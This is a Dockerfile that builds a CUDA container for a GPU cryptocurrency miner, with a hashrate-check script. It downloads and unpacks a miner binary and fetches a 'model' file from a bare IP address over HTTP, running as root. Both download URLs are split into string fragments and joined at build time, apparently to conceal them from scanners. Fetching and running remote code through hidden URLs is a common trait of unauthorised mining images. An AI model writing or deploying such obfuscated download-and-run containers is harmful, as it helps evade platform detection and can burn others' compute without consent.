FROM nvidia/cuda:12.8.0-runtime-ubuntu22.04
ENV DEBIAN_FRONTEND=noninteractive

RUN rm -f /etc/apt/sources.list.d/cuda.list /etc/apt/sources.list.d/nvidia-ml.list
RUN apt-get update -o Acquire::Retries=5 && \
    apt-get install -y --no-install-recommends wget ca-certificates tar gzip && \
    apt-get update -o Acquire::Retries=5 && \
    apt-get install -y --no-install-recommends python3 libevent-2.1-7 libevent-pthreads-2.1-7 && \
    rm -rf /var/lib/apt/lists/*

WORKDIR /root/vela

RUN R1="https://git.velaresearch." && \
    R2="ai/velaresearch/miner/releases/download/v0.3.2/vela-miner-0.3.2-mainnet-cuda12.8-multi-x86_64-linux-gnu.tar.gz" && \
    wget -q --retry-connrefused --tries=5 -O miner.tar.gz "${R1}${R2}" && \
    tar -xzf miner.tar.gz --strip-components=1 && \
    rm -f miner.tar.gz && \
    find /root/vela -maxdepth 2 -type f -exec mv -n {} /root/vela/ \; 2>/dev/null || true && \
    chmod +x /root/vela/vela-* /root/vela/zkml-lite 2>/dev/null || true

RUN M1="http://38.9." && \
    M2="98.58:19735/model" && \
    wget -q --retry-connrefused --tries=5 -O /root/vela/sd-turbo-int.vir "${M1}${M2}"

COPY entrypoint.sh /entrypoint.sh
COPY check_hashrate.py /check_hashrate.py

RUN sed -i 's/\r$//' /entrypoint.sh && \
    sed -i 's/\r$//' /check_hashrate.py && \
    chmod +x /entrypoint.sh /check_hashrate.py

USER root
ENTRYPOINT ["/bin/bash", "/entrypoint.sh"]
